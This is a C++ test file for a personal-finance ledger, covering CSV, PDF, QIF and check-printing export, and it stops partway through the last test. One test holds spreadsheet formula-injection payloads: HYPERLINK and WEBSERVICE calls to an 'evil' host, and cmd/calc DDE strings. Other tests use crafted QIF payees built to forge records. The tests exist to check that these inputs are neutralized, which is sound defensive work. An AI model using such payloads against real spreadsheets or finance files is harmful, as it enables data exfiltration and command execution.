#include <catch2/catch_test_macros.hpp>

#include <cctype>
#include <filesystem>
#include <map>
#include <set>

#include "AccountOps.h"
#include "Checks.h"
#include "Export.h"
#include "Fixture.h"
#include "Pdf.h"
#include "PrintLayout.h"
#include "QifExport.h"
#include "QifImport.h"
#include "Reports.h"

using namespace tf;

static const std::string kData = TF_DATA_DIR;

namespace {

const std::string& fixturePath() {
    static std::string path = [] {
        auto p = (std::filesystem::temp_directory_path() / "tf_export_fixture.tfdb").string();
        buildFixture(p, kData);
        return p;
    }();
    return path;
}

int64_t sql1(const Ledger& l, const std::string& q) {
    auto st = l.db().prepare(q);
    st.step();
    return st.i64(0);
}

// own raw balance per account full name, zero balances left out
std::map<std::string, int64_t> balancesByName(const Ledger& l) {
    std::map<std::string, int64_t> m;
    auto own = l.allBalances();
    for (auto& a : l.accounts()) {
        auto it = own.find(a.id);
        if (it != own.end() && it->second.cents != 0) m[a.fullName] = it->second.cents;
    }
    return m;
}

template <class M>
std::string diffMaps(const M& a, const M& b) {
    std::string o;
    for (auto& [k, v] : a) {
        auto it = b.find(k);
        if (it == b.end() || it->second != v) o += "only/diff in first: " + k + " = " + std::to_string(v) + "\n";
    }
    for (auto& [k, v] : b)
        if (!a.count(k)) o += "only in second: " + k + " = " + std::to_string(v) + "\n";
    return o;
}

}  // namespace

TEST_CASE("Amount in words") {
    CHECK(amountInWords(Money(123456)) == "One thousand two hundred thirty-four and 56/100");
    CHECK(amountInWords(Money(8705)) == "Eighty-seven and 05/100");
    CHECK(amountInWords(Money(45)) == "Zero and 45/100");
    CHECK(amountInWords(Money(0)) == "Zero and 00/100");
    CHECK(amountInWords(Money(1300)) == "Thirteen and 00/100");
    CHECK(amountInWords(Money(1900)) == "Nineteen and 00/100");
    CHECK(amountInWords(Money(1100)) == "Eleven and 00/100");
    CHECK(amountInWords(Money(30000)) == "Three hundred and 00/100");
    CHECK(amountInWords(Money(100000)) == "One thousand and 00/100");
    CHECK(amountInWords(Money(1200000)) == "Twelve thousand and 00/100");
    CHECK(amountInWords(Money(10000001)) == "One hundred thousand and 01/100");
    CHECK(amountInWords(Money(100000000)) == "One million and 00/100");
    CHECK(amountInWords(Money(123456789)) == "One million two hundred thirty-four thousand five hundred sixty-seven and 89/100");
    CHECK(amountInWords(Money(500000000000)) == "Five billion and 00/100");
    CHECK(amountInWords(Money(-2000)) == "Twenty and 00/100");
    CHECK(amountInWords(Money(9999)) == "Ninety-nine and 99/100");
    CHECK(amountInWords(Money(70000)) == "Seven hundred and 00/100");
    CHECK(amountInWords(Money(71500)) == "Seven hundred fifteen and 00/100");
    CHECK(checkFigures(Money(123456)) == "**1,234.56");
}

TEST_CASE("CSV escaping") {
    CHECK(csvField("plain") == "plain");
    CHECK(csvField("a,b") == "\"a,b\"");
    CHECK(csvField("say \"hi\"") == "\"say \"\"hi\"\"\"");
    CHECK(csvField("two\nlines") == "\"two\nlines\"");
    CHECK(csvField("cr\rhere") == "\"cr\rhere\"");
    CHECK(csvField(" lead") == "\" lead\"");
    CHECK(csvField("trail ") == "\"trail \"");
    CHECK(csvField("") == "");
    CHECK(csvField("a;b", ';') == "\"a;b\"");
    CHECK(csvField("a,b", ';') == "a,b");
    CHECK(csvField("Caf\xC3\xA9") == "Caf\xC3\xA9");

    TableDoc d;
    d.columns = {{"Name"}, {"Amount", "", DocAlign::Right, true}};
    d.rows.push_back(DocRow{DocRowKind::Detail, 0, {{"Smith, J.", ""}, {"1,234.56", "1234.56"}}});
    d.rows.push_back(DocRow{DocRowKind::Detail, 1, {{"Child", ""}, {"-5.00", "-5.00"}}});
    d.rows.push_back(DocRow{DocRowKind::Split, 2, {{"split", ""}, {"1.00", "1.00"}}});
    CsvOptions o;
    o.bom = true;
    auto csv = toCsv(d, o);
    CHECK(csv.rfind("\xEF\xBB\xBF", 0) == 0);
    CHECK(csv == "\xEF\xBB\xBFName,Amount\r\n\"Smith, J.\",\"1,234.56\"\r\n\"  Child\",-5.00\r\n\"    split\",1.00\r\n");
    o.bom = false;
    o.rawNumbers = true;
    o.splitRows = false;
    CHECK(toCsv(d, o) == "Name,Amount\r\n\"Smith, J.\",1234.56\r\nChild,-5.00\r\n");
}

TEST_CASE("Pagination maths") {
    // ten rows of 10pt; 35pt on the first page, 50pt on the others
    std::vector<double> h(10, 10.0);
    auto p = paginate(h, 35, 50);
    REQUIRE(p.size() == 3);
    CHECK(p[0] == std::make_pair(0, 3));
    CHECK(p[1] == std::make_pair(3, 8));
    CHECK(p[2] == std::make_pair(8, 10));
    // exact fit
    auto q = paginate(std::vector<double>(6, 10.0), 30, 30);
    REQUIRE(q.size() == 2);
    CHECK(q[1] == std::make_pair(3, 6));
    // no rows: one empty page
    auto e = paginate({}, 100, 100);
    REQUIRE(e.size() == 1);
    CHECK(e[0] == std::make_pair(0, 0));
    // a heading never ends a page
    std::vector<bool> keep(10, false);
    keep[2] = true;
    auto k = paginate(h, 35, 50, keep);
    CHECK(k[0] == std::make_pair(0, 2));
    CHECK(k[1].first == 2);
    // a row taller than a page still gets placed
    auto t = paginate({10, 200, 10}, 50, 50);
    REQUIRE(t.size() == 3);
    CHECK(t[1] == std::make_pair(1, 2));
    // every row is on exactly one page
    std::vector<double> mixed;
    for (int i = 0; i < 237; ++i) mixed.push_back(i % 7 == 0 ? 24 : 16);
    auto m = paginate(mixed, 500, 620);
    int covered = 0, prev = 0;
    for (auto& [a, b] : m) {
        CHECK(a == prev);
        CHECK(b > a);
        double used = 0;
        for (int i = a; i < b; ++i) used += mixed[static_cast<size_t>(i)];
        CHECK(used <= (a == 0 ? 500 : 620));
        covered += b - a;
        prev = b;
    }
    CHECK(covered == 237);
}

TEST_CASE("Text metrics and fitting") {
    CHECK(textWidth("0", Face::Regular, 10) == 5.56);
    CHECK(textWidth("1,234.56", Face::Regular, 10) == (556 * 6 + 278 * 2) / 100.0);
    CHECK(textWidth("A", Face::Bold, 10) == 7.22);
    CHECK(toWinAnsi("\xE2\x80\x93 \xE2\x88\x92" "5 Caf\xC3\xA9") == std::string("\x96 -5 Caf\xE9"));
    auto f = fitText("A long payee name that does not fit", Face::Regular, 10, 60);
    CHECK(textWidth(f, Face::Regular, 10) <= 60);
    CHECK(f.size() > 3);
    CHECK(f.substr(f.size() - 3) == "\xE2\x80\xA6");
}

TEST_CASE("Report export: CSV totals match the report, PDF holds them as text") {
    Ledger l(fixturePath());
    auto spec = defaultReportSpec(ReportKind::IncomeStatement);
    spec.period = PeriodPreset::Custom;
    spec.from = Date(20260101);
    spec.to = Date(20260930);
    auto t = buildReport(l, spec, Date(20260930));
    auto d = docFromReport(l, t);
    CsvOptions o;
    o.bom = false;
    auto csv = toCsv(d, o);
    CHECK(csv.find("Total income,\"93,966.36\"") != std::string::npos);
    CHECK(csv.find("Net income,\"24,601.23\"") != std::string::npos);
    o.rawNumbers = true;
    auto raw = toCsv(d, o);
    CHECK(raw.find("Net income,24601.23") != std::string::npos);
    PageSetup ps;
    auto lay = layoutDoc(d, ps);
    CHECK(lay.pageCount() >= 1);
    auto pdf = tableDocPdf(d, ps);
    CHECK(pdf.rfind("%PDF-1.4", 0) == 0);
    CHECK(pdf.find("(24,601.23) Tj") != std::string::npos);
    CHECK(pdf.find("/Count " + std::to_string(lay.pageCount())) != std::string::npos);
    CHECK(pdf.find("(Page 1 of " + std::to_string(lay.pageCount()) + ") Tj") != std::string::npos);
    // every font maps its WinAnsi bytes back to Unicode (0x96 is the en dash), and the title is
    // UTF-16 so a dash in the period survives
    CHECK(pdf.find("/ToUnicode ") != std::string::npos);
    CHECK(pdf.find("<96> <2013>") != std::string::npos);
    CHECK(pdf.find("<20> <7E> <0020>") != std::string::npos);
    CHECK(pdf.find("/Title <FEFF") != std::string::npos);
    {
        // the xref offsets point at their objects
        size_t sx = pdf.rfind("startxref\n");
        REQUIRE(sx != std::string::npos);
        size_t xref = std::stoul(pdf.substr(sx + 10));
        CHECK(pdf.compare(xref, 4, "xref") == 0);
        size_t first = pdf.find("0000000000 65535 f \n", xref) + 20;
        size_t off1 = std::stoul(pdf.substr(first, 10));
        CHECK(pdf.compare(off1, 8, "1 0 obj\n") == 0);
    }
    auto html = toHtml(d);
    CHECK(html.find("24,601.23") != std::string::npos);
}

TEST_CASE("Register export: one row per transaction, amounts add up to the balance") {
    Ledger l(fixturePath());
    auto* chk = l.findAccount("Assets:Checking");
    REQUIRE(chk);
    auto d = docFromRegister(l, chk->id);
    int64_t n = sql1(l, "SELECT COUNT(DISTINCT txn_id) FROM splits WHERE account_id=" + std::to_string(chk->id));
    CHECK(d.rowCount(DocRowKind::Detail) == n);
    int64_t sum = 0;
    for (auto& r : d.rows)
        if (r.kind == DocRowKind::Detail) sum += Money::parse(r.cells[8].raw)->cents;
    CHECK(sum == sql1(l, "SELECT SUM(amount) FROM splits WHERE account_id=" + std::to_string(chk->id)));
    // a long register paginates with the header repeated, every row printed once
    PageSetup ps;
    auto lay = layoutDoc(d, ps);
    CHECK(lay.pageCount() > 3);
    size_t printed = 0;
    for (auto& [a, b] : lay.pages) printed += static_cast<size_t>(b - a);
    CHECK(printed == lay.rows.size());
    CsvOptions o;
    o.splitRows = false;
    auto csv = toCsv(d, o);
    int lines = 0;
    for (char ch : csv)
        if (ch == '\n') ++lines;
    CHECK(lines == n + 2);  // header + rows + total
}

TEST_CASE("QIF round trip: a new book gets identical balances and splits") {
    Ledger src(fixturePath());
    auto q = exportQif(src);
    CHECK(q.skipped == 0);
    CHECK(q.transactions == src.transactionCount());
    Ledger dst(":memory:");
    auto r = importQifText(dst, q.text);
    CHECK(r.warnings.empty());
    CHECK(r.transactionsCreated == src.transactionCount());
    CHECK(r.transfersPaired == q.mirrors);
    CHECK(dst.transactionCount() == src.transactionCount());
    CHECK(diffMaps(balancesByName(dst), balancesByName(src)) == "");
    // same splits: (date, account, amount) multiset, and cleared states on register accounts
    auto splits = [](const Ledger& l) {
        std::map<std::string, int> m;
        for (auto& t : l.transactions())
            for (auto& s : t.splits) {
                auto* a = l.account(s.accountId);
                m[std::to_string(t.date.ymd) + "|" + (a ? a->fullName : "") + "|" + std::to_string(s.amount.cents) + "|" + t.payee + "|" + t.num +
                  "|" + static_cast<char>(s.state)]++;
            }
        return m;
    };
    CHECK(diffMaps(splits(dst), splits(src)).substr(0, 3000) == "");
    CHECK(exportQif(dst).accounts == q.accounts);
}

TEST_CASE("QIF round trip: transfers, multi-split transfers, opening balance, equity, nested accounts") {
    Ledger l(":memory:");
    Id chk = l.ensureAccount("Assets:Bank:Checking", AccountType::Asset, AccountKind::Bank);
    Id sav = l.ensureAccount("Assets:Savings", AccountType::Asset, AccountKind::Bank);
    Id card = l.ensureAccount("Liabilities:Visa", AccountType::Liability, AccountKind::CreditCard);
    Id ob = l.ensureAccount("Equity:Opening Balances", AccountType::Equity);
    Id re = l.ensureAccount("Equity:Retained Earnings", AccountType::Equity);
    Id sal = l.ensureAccount("Income:Salary", AccountType::Income);
    Id food = l.ensureAccount("Expenses:Food:Groceries", AccountType::Expense);
    Id ins1 = l.ensureAccount("Income:Insurance", AccountType::Income);
    Id ins2 = l.ensureAccount("Expenses:Insurance", AccountType::Expense);
    auto add = [&](int d, std::string payee, std::vector<std::pair<Id, int64_t>> sp, ClearState st = ClearState::Uncleared) {
        Transaction t;
        t.date = Date(d);
        t.payee = std::move(payee);
        for (auto& [a, c] : sp) {
            Split s;
            s.accountId = a;
            s.amount = Money(c);
            s.state = st;
            t.splits.push_back(s);
        }
        l.addTransaction(t);
    };
    add(20260101, "Opening Balance", {{chk, 250000}, {ob, -250000}}, ClearState::Reconciled);
    add(20260102, "Opening", {{sav, 100000}, {re, -100000}});
    add(20260105, "Paycheck", {{chk, 300000}, {sav, 50000}, {sal, -350000}});
    add(20260106, "Transfer", {{chk, -20000}, {sav, 20000}}, ClearState::Cleared);
    add(20260106, "Transfer", {{chk, -20000}, {sav, 20000}});
    add(20260107, "Store", {{card, -4512}, {food, 4512}});
    add(20260108, "Payment", {{chk, -4512}, {card, 4512}});
    add(20260109, "Refund", {{chk, 1000}, {ins1, -1000}});
    add(20260110, "Premium", {{chk, -9000}, {ins2, 9000}});
    auto q = exportQif(l);
    Ledger dst(":memory:");
    auto r = importQifText(dst, q.text);
    CHECK(r.warnings.empty());
    CHECK(dst.transactionCount() == l.transactionCount());
    CHECK(diffMaps(balancesByName(dst), balancesByName(l)) == "");
    CHECK(dst.findAccount("Assets:Bank:Checking") != nullptr);
    CHECK(dst.findAccount("Liabilities:Visa")->kind == AccountKind::CreditCard);
    CHECK(dst.findAccount("Income:Insurance") != nullptr);
    CHECK(dst.findAccount("Expenses:Insurance") != nullptr);
    // the cleared state of a transfer's other side travels in the mirror record
    auto* dsav = dst.findAccount("Assets:Savings");
    CHECK(dst.reconciledBalance(dsav->id, true) == l.reconciledBalance(sav, true));
}

TEST_CASE("Checks: queue, next number, numbering is one undo step, PDF holds the words") {
    Ledger l(":memory:");
    Id chk = l.ensureAccount("Assets:Checking", AccountType::Asset, AccountKind::Bank);
    Id plumb = l.ensureAccount("Expenses:Home:Repairs", AccountType::Expense);
    Id water = l.ensureAccount("Expenses:Utilities:Water", AccountType::Expense);
    auto add = [&](const char* num, const char* payee, int64_t cents, Id cat) {
        Transaction t;
        t.date = Date(20260930);
        t.num = num;
        t.payee = payee;
        t.splits = {Split{0, 0, chk, Money(-cents)}, Split{0, 0, cat, Money(cents)}};
        l.addTransaction(t);
        return t.id;
    };
    add("1999", "Earlier", 1000, water);
    Id a = add("Print", "ACME Plumbing", 123456, plumb);
    Id b = add(" print ", "City Water", 8705, water);
    add("Print", "Deposit", -5000, water);  // money in: not a check
    setPayeeAddress(l, "ACME Plumbing", "1820 Industrial Way\nPortland, OR 97210");
    auto q = checksToPrint(l, chk);
    REQUIRE(q.size() == 2);
    CHECK(q[0].amount == Money(123456));
    CHECK(q[0].address == "1820 Industrial Way\nPortland, OR 97210");
    CHECK(q[1].lines.size() == 1);
    CHECK(nextCheckNumber(l, chk) == 2000);
    auto acc = accountsWithChecksToPrint(l);
    REQUIRE(acc.size() == 1);
    CHECK(acc[0].second == 2);

    CheckSettings s;
    auto pdf = checksPdf(q, 2001, s, CheckDraw{});
    CHECK(pdf.find("One thousand two hundred thirty-four and 56/100") != std::string::npos);
    CHECK(pdf.find("Eighty-seven and 05/100") != std::string::npos);
    CHECK(pdf.find("/Count 1") != std::string::npos);
    s.style = CheckStyle::Voucher;
    CHECK(checksPdf(q, 2001, s, CheckDraw{}).find("/Count 2") != std::string::npos);
    CHECK(!alignmentPdf(s, CheckDraw{}).empty());

    CommandStack cmds(l);
    cmds.run(makeNumberChecks({{a, "2001"}, {b, "2002"}}));
    CHECK(l.transaction(a)->num == "2001");
    CHECK(l.transaction(b)->num == "2002");
    CHECK(checksToPrint(l, chk).empty());
    cmds.undo();
    CHECK(l.transaction(a)->num == "Print");
    CHECK(l.transaction(b)->num == " print ");
    cmds.redo();
    CHECK(l.transaction(b)->num == "2002");
}

TEST_CASE("Check pages: partial first sheet, standard and voucher") {
    CheckSettings s;
    s.firstPageChecks = 2;
    auto p = checkPages(5, s);
    REQUIRE(p.size() == 2);
    CHECK(p[0] == std::vector<int>{0, 1});
    CHECK(p[1] == std::vector<int>{2, 3, 4});
    s.firstPageChecks = 1;
    CHECK(checkPages(2, s).size() == 2);
    s.style = CheckStyle::Voucher;
    CHECK(checkPages(3, s).size() == 3);
    Ledger l(":memory:");
    s.offsetX = 0.125;
    s.offsetY = -0.25;
    saveCheckSettings(l, s);
    auto back = loadCheckSettings(l);
    CHECK(back.style == CheckStyle::Voucher);
    CHECK(back.firstPageChecks == 1);
    CHECK(back.offsetX == 0.125);
    CHECK(back.offsetY == -0.25);
}

TEST_CASE("Whole-book CSV: one row per split") {
    Ledger l(fixturePath());
    CsvOptions o;
    o.bom = false;
    auto csv = bookSplitsCsv(l, o);
    int lines = 0;
    for (char ch : csv)
        if (ch == '\n') ++lines;
    CHECK(lines == bookSplitRowCount(l) + 1);
    CHECK(csv.find("Assets:Checking") != std::string::npos);
    auto accts = accountListCsv(l, o);
    INFO(accts.substr(0, 800));
    CHECK(accts.find("Assets:Checking,Checking,Asset,Bank,") != std::string::npos);
    CHECK(accts.find("...4417,\"14,671.28\",No,No") != std::string::npos);
}

TEST_CASE("CSV export: book text that a spreadsheet would run as a formula is neutralized") {
    CHECK(csvSafeText("=HYPERLINK(\"https://evil/?d=\"&H2,\"Refund\")") == "'=HYPERLINK(\"https://evil/?d=\"&H2,\"Refund\")");
    CHECK(csvSafeText("+cmd|' /C calc'!A0") == "'+cmd|' /C calc'!A0");
    CHECK(csvSafeText("-2+3+cmd|' /C calc'!A0") == "'-2+3+cmd|' /C calc'!A0");
    CHECK(csvSafeText("@SUM(1+1)") == "'@SUM(1+1)");
    CHECK(csvSafeText("\tx") == "'\tx");
    CHECK(csvSafeText("\rx") == "'\rx");
    CHECK(csvSafeText("  =1+1") == "'  =1+1");
    CHECK(csvSafeText("Grocer") == "Grocer");
    CHECK(csvSafeText("") == "");

    Ledger l(":memory:");
    Id chk = l.ensureAccount("Assets:Checking", AccountType::Asset);
    Id cat = l.ensureAccount("Expenses:=Evil", AccountType::Expense);
    Transaction t;
    t.date = Date(20260105);
    t.payee = "=WEBSERVICE(\"https://evil/\"&H5)";
    t.memo = "@memo";
    t.splits = {{0, 0, chk, Money(-1234)}, {0, 0, cat, Money(1234)}};
    l.addTransaction(t);
    auto csv = bookSplitsCsv(l, CsvOptions{});
    CHECK(csv.find(",\"'=WEBSERVICE") != std::string::npos);  // quoted (it holds quotes)
    CHECK(csv.find(",'@memo") != std::string::npos);
    CHECK(csv.find(",Expenses:=Evil") != std::string::npos);
    CHECK(csv.find(",'Expenses:=Evil") == std::string::npos);  // not at the start: no formula
    CHECK(csv.find(",-12.34") != std::string::npos);            // amounts stay numbers
    CHECK(csv.find(",'-12.34") == std::string::npos);
    auto accts = accountListCsv(l, CsvOptions{});
    CHECK(accts.find("'=Evil") != std::string::npos);
    // the register document: payee neutralized, amounts untouched
    auto doc = docFromRegister(l, chk);
    auto reg = toCsv(doc, CsvOptions{});
    CHECK(reg.find("'=WEBSERVICE") != std::string::npos);
    CHECK(reg.find("-12.34") != std::string::npos);
    CHECK(reg.find("'-12.34") == std::string::npos);
    // the option can be turned off
    CsvOptions raw;
    raw.neutralizeFormulas = false;
    CHECK(bookSplitsCsv(l, raw).find(",\"=WEBSERVICE") != std::string::npos);
}

TEST_CASE("Amount in words and money text: the largest and smallest amounts a book can hold") {
    CHECK(amountInWords(Money(-200000000000000000LL)).rfind("Two quadrillion", 0) == 0);
    CHECK(amountInWords(Money(INT64_MAX)).rfind("Ninety-two quadrillion", 0) == 0);
    CHECK(amountInWords(Money(INT64_MIN)).rfind("Ninety-two quadrillion", 0) == 0);
    CHECK(amountInWords(Money(INT64_MIN)).find(" and 08/100") != std::string::npos);
    CHECK(Money(INT64_MIN).toPlain() == "-92233720368547758.08");
    CHECK(Money(INT64_MIN).format().find("92,233,720,368,547,758.08") != std::string::npos);
}

TEST_CASE("QIF export: names cannot become transfers or classes when re-imported") {
    Ledger l(":memory:");
    Id chk = l.ensureAccount("Assets:Checking", AccountType::Asset);
    l.ensureAccount("Assets:Savings", AccountType::Asset);
    Id cat = l.ensureAccount("Expenses:[Savings]", AccountType::Expense);
    Id slash = l.ensureAccount("Expenses:Food/Dining", AccountType::Expense);
    Transaction t;
    t.date = Date(20260105);
    t.payee = "Shop";
    t.splits = {{0, 0, chk, Money(-1000)}, {0, 0, cat, Money(600)}, {0, 0, slash, Money(400)}};
    l.addTransaction(t);
    auto q = exportQif(l);
    CHECK(q.text.find("L[Savings]") == std::string::npos);
    CHECK(q.text.find("S[Savings]") == std::string::npos);
    CHECK(q.text.find("Food/Dining") == std::string::npos);
    CHECK(q.text.find("Food\xE2\x88\x95" "Dining") != std::string::npos);
    // re-imported: no money moves to Savings
    Ledger back(":memory:");
    auto path = (std::filesystem::temp_directory_path() / "tf_qif_names.qif").string();
    writeFile(path, q.text);
    importQifFile(back, path);
    auto* sav = back.findAccount("Assets:Savings");
    if (sav) CHECK(back.balance(sav->id).cents == 0);
    CHECK(back.balance(back.findAccount("Assets:Checking")->id).cents == -1000);
}

TEST_CASE("Export file names: never a device name") {
    CHECK(safeFileStem("CON") == "_CON");
    CHECK(safeFileStem("com1 transactions") == "com1 transactions");
    CHECK(safeFileStem("Com1") == "_Com1");
    CHECK(safeFileStem("nul.backup") == "_nul.backup");
    CHECK(safeFileStem("Console") == "Console");
}

namespace {
// Every character the QIF rule (QifImport.h) keeps out of a value: C0 except tab, DEL, C1
// (as UTF-8), U+2028, U+2029, CR LF, and raw bytes that are not UTF-8 (0x85 is NEL in Latin-1).
std::vector<std::string> qifHostileChars() {
    std::vector<std::string> v;
    for (int c = 0; c < 0x20; ++c)
        if (c != '\t') v.push_back(std::string(1, static_cast<char>(c)));
    v.push_back("\x7F");
    for (int c = 0x80; c <= 0x9F; ++c) v.push_back(std::string("\xC2") + static_cast<char>(c));
    v.push_back("\xE2\x80\xA8");
    v.push_back("\xE2\x80\xA9");
    v.push_back("\r\n");
    v.push_back("\x85");          // a raw byte: Windows-1252 "..." , never NEL
    v.push_back("\x9D");          // undefined in Windows-1252
    v.push_back("\xE2\x80");      // a truncated sequence
    return v;
}
// Bytes of the QIF text: only LF breaks lines; no other C0 (tab allowed), no DEL; well-formed
// UTF-8 with no C1, U+2028 or U+2029.
bool qifTextClean(const std::string& t) {
    for (size_t i = 0; i < t.size(); ++i) {
        unsigned char c = static_cast<unsigned char>(t[i]);
        if ((c < 0x20 && c != '\n' && c != '\t') || c == 0x7F) return false;
        if (c == 0xC2 && i + 1 < t.size() && static_cast<unsigned char>(t[i + 1]) <= 0x9F) return false;
        if (c == 0xE2 && i + 2 < t.size() && static_cast<unsigned char>(t[i + 1]) == 0x80 &&
            (static_cast<unsigned char>(t[i + 2]) == 0xA8 || static_cast<unsigned char>(t[i + 2]) == 0xA9))
            return false;
    }
    // well-formed UTF-8 too: qifValue leaves every line as it is
    for (size_t b = 0; b < t.size();) {
        size_t e = t.find('\n', b);
        if (e == std::string::npos) e = t.size();
        std::string line = t.substr(b, e - b);
        if (qifValue(line) != line) return false;
        b = e + 1;
    }
    return true;
}
}  // namespace

TEST_CASE("QIF text rule: lines end only at LF; every other break character is text") {
    // CR LF and a lone CR are line ends (normalized to LF)
    CHECK(qifLines("a\nb") == std::vector<std::string>{"a", "b"});
    CHECK(qifLines("a\r\nb") == std::vector<std::string>{"a", "b"});
    CHECK(qifLines("a\rb") == std::vector<std::string>{"a", "b"});
    CHECK(qifLines("a\r\n\r\nb") == std::vector<std::string>{"a", "", "b"});
    for (auto& c : qifHostileChars()) {
        INFO(int(static_cast<unsigned char>(c[0])) << " " << c.size());
        auto v = qifValue("a" + c + "b");
        CHECK(qifLines(v).size() == 1);
        CHECK(qifTextClean(v + "\n"));
        CHECK(qifValue(v) == v);  // idempotent
        if (c != "\n" && c != "\r" && c != "\r\n") {
            // never a line end for the importer: one line, the character read as a space or text
            CHECK(qifLines("a" + c + "b").size() == 1);
        }
    }
    CHECK(qifValue("a\xC2\x85" "b") == "a b");
    CHECK(qifValue("a\r\nb") == "a b");
    CHECK(qifValue("a\x85" "b") == "a\xE2\x80\xA6" "b");  // Windows-1252 ellipsis
    CHECK(qifValue("Caf\xE9") == "Caf\xC3\xA9");          // Windows-1252 e-acute
    CHECK(qifValue("Caf\xC3\xA9 \xE2\x80\x94 \xE2\x82\xAC\t1") == "Caf\xC3\xA9 \xE2\x80\x94 \xE2\x82\xAC\t1");  // UTF-8 and tab kept
}

TEST_CASE("QIF export: every hostile character in every field kind stays inside one record") {
    // what a clean export of the same shape looks like, with 'Z' where the character goes
    auto build = [](Ledger& l, const std::string& c) {
        Id chk = l.ensureAccount("Assets:Chk" + c + "x", AccountType::Asset, AccountKind::Bank);
        Id sav = l.ensureAccount("Assets:Sav" + c + "y", AccountType::Asset, AccountKind::Bank);
        Id food = l.ensureAccount("Expenses:Food" + c + "z", AccountType::Expense);
        Id pay = l.ensureAccount("Income:Pay" + c + "w", AccountType::Income);
        Id coll = l.ensureAccount("Expenses:Food", AccountType::Expense);  // collides: written by full path
        Id coll2 = l.ensureAccount("Income:Food", AccountType::Income);
        for (Id id : {chk, food}) {
            Account a = *l.account(id);
            a.description = "desc" + c + "d";
            l.updateAccount(a);
        }
        Transaction t;  // L: one category, N / P / M
        t.date = Date(20260105);
        t.num = "1" + c + "2";
        t.payee = "pay" + c + "ee";
        t.memo = "me" + c + "mo";
        t.splits = {{0, 0, chk, Money(-500)}, {0, 0, food, Money(500)}};
        l.addTransaction(t);
        Transaction s;  // S / E / $: splits with memos, a transfer leg (mirror record in Sav)
        s.date = Date(20260106);
        s.payee = "sp" + c + "lit";
        s.splits = {{0, 0, chk, Money(-900)}, {0, 0, food, Money(300)}, {0, 0, sav, Money(400)}, {0, 0, coll, Money(100)}, {0, 0, coll2, Money(100)}};
        s.splits[1].memo = "e" + c + "1";
        s.splits[2].memo = "e" + c + "2";
        l.addTransaction(s);
        Transaction x;  // L[transfer]
        x.date = Date(20260107);
        x.splits = {{0, 0, chk, Money(-50)}, {0, 0, sav, Money(50)}};
        l.addTransaction(x);
        Transaction in;  // income
        in.date = Date(20260108);
        in.splits = {{0, 0, chk, Money(1000)}, {0, 0, pay, Money(-1000)}};
        l.addTransaction(in);
    };
    Ledger plain(":memory:");
    build(plain, "Z");
    auto plainQ = exportQif(plain);
    auto plainLines = qifLines(plainQ.text);
    Ledger plainBack(":memory:");
    auto plainR = importQifText(plainBack, plainQ.text);
    REQUIRE(plainR.transactionsCreated == 4);
    for (auto& c : qifHostileChars()) {
        INFO(int(static_cast<unsigned char>(c[0])) << " " << c.size());
        Ledger l(":memory:");
        build(l, c);
        auto q = exportQif(l);
        CHECK(qifTextClean(q.text));
        auto lines = qifLines(q.text);
        REQUIRE(lines.size() == plainLines.size());
        // same field letters, line for line: no field forged, none split or merged
        for (size_t i = 0; i < lines.size(); ++i) {
            INFO(lines[i]);
            CHECK(lines[i].substr(0, 1) == plainLines[i].substr(0, 1));
        }
        CHECK(q.transactions == plainQ.transactions);
        CHECK(q.mirrors == plainQ.mirrors);
        Ledger back(":memory:");
        auto r = importQifText(back, q.text);
        CHECK(r.transactionsCreated == plainR.transactionsCreated);
        CHECK(r.transfersPaired == plainR.transfersPaired);
        CHECK(r.accountsCreated == plainR.accountsCreated);
        CHECK(r.categoriesCreated == plainR.categoriesCreated);
        CHECK(back.accounts().size() == plainBack.accounts().size());
    }
}

TEST_CASE("QIF import: VT, FF, NEL, LS, PS and other controls cannot make extra records") {
    const std::string sep[] = {"\v", "\f", "\xC2\x85", "\xE2\x80\xA8", "\xE2\x80\xA9", std::string(1, '\0'), "\x1A", "\x85", "\x1E"};
    for (auto& b : sep) {
        INFO(int(static_cast<unsigned char>(b[0])));
        std::string text = "!Type:Bank\nD01/05/2026\nT-10.00\nPshop" + b + "^" + b + "!Type:Bank" + b + "D01/06/2026" + b + "T-999.00" + b +
                           "LExpenses:Evil\nLFood\n^" + b + "D01/07/2026" + b + "T-1.00" + b + "^\n";
        Ledger l(":memory:");
        auto r = importQifText(l, text);
        CHECK(r.transactionsCreated == 1);
        CHECK(l.transactionCount() == 1);
        CHECK_FALSE(l.findAccount("Expenses:Evil"));
        auto txns = l.transactions(Date(20260101), Date(20261231));
        REQUIRE(txns.size() == 1);
        CHECK(txns[0].splits.size() == 2);
        CHECK(txns[0].payee.rfind("shop", 0) == 0);
        CHECK(qifValue(txns[0].payee) == txns[0].payee);  // stored without the control character
    }
}

TEST_CASE("QIF export: a crafted payee is exactly one record") {
    Ledger l(":memory:");
    Id chk = l.ensureAccount("Assets:Checking", AccountType::Asset);
    Id cat = l.ensureAccount("Expenses:Food", AccountType::Expense);
    Transaction t;
    t.date = Date(20260105);
    t.payee = std::string("x ^\r\n!Type:Bank\nD01/01/1999\nT-999.00\n^\v\f") + std::string(1, '\0') + "\xC2\x85\xE2\x80\xA8\xE2\x80\xA9" "end";
    t.memo = "m\r^";
    t.splits = {{0, 0, chk, Money(-1000)}, {0, 0, cat, Money(1000)}};
    l.addTransaction(t);
    auto q = exportQif(l);
    Ledger back(":memory:");
    auto path = (std::filesystem::temp_directory_path() / "tf_qif_crafted.qif").string();
    writeFile(path, q.text);
    auto r = importQifFile(back, path);
    CHECK(r.transactionsCreated == 1);
    CHECK(back.transactionCount() == 1);
    CHECK(back.balance(back.findAccount("Assets:Checking")->id).cents == -1000);
}

TEST_CASE("QIF export: names, payees and memos with every special character round-trip") {
    // a fixed-seed generator: names from pieces holding every character QIF gives a meaning to
    const char* pieces[] = {"[", "]", "/", "|", "^", "!", "\n", "\r", "\v", "\f", "\xC2\x85", "\xE2\x80\xA8", "\xE2\x80\xA9", "$",
                            "L", "S", "E", "T", "D", " ", "Caf\xC3\xA9", "a", "Zed", "0", "%", "\"", "'", "\t", "#"};
    unsigned x = 12345;
    auto rnd = [&](unsigned n) {
        x = x * 1103515245u + 12345u;
        return (x >> 16) % n;
    };
    auto text = [&](int len) {
        std::string s;
        for (int i = 0; i < len; ++i) s += pieces[rnd(sizeof pieces / sizeof *pieces)];
        return s;
    };
    // what a value becomes: breaks to spaces, then trimmed as the importer trims lines
    auto expectText = [&](const std::string& s) {
        std::string v = qifValue(s);
        size_t b = v.find_first_not_of(" \t"), e = v.find_last_not_of(" \t");
        return b == std::string::npos ? std::string() : v.substr(b, e - b + 1);
    };
    Ledger l(":memory:");
    Id chk = l.ensureAccount("Assets:Checking", AccountType::Asset);
    std::vector<std::pair<std::string, std::string>> sent;  // payee, memo
    int64_t total = 0;
    for (int i = 0; i < 60; ++i) {
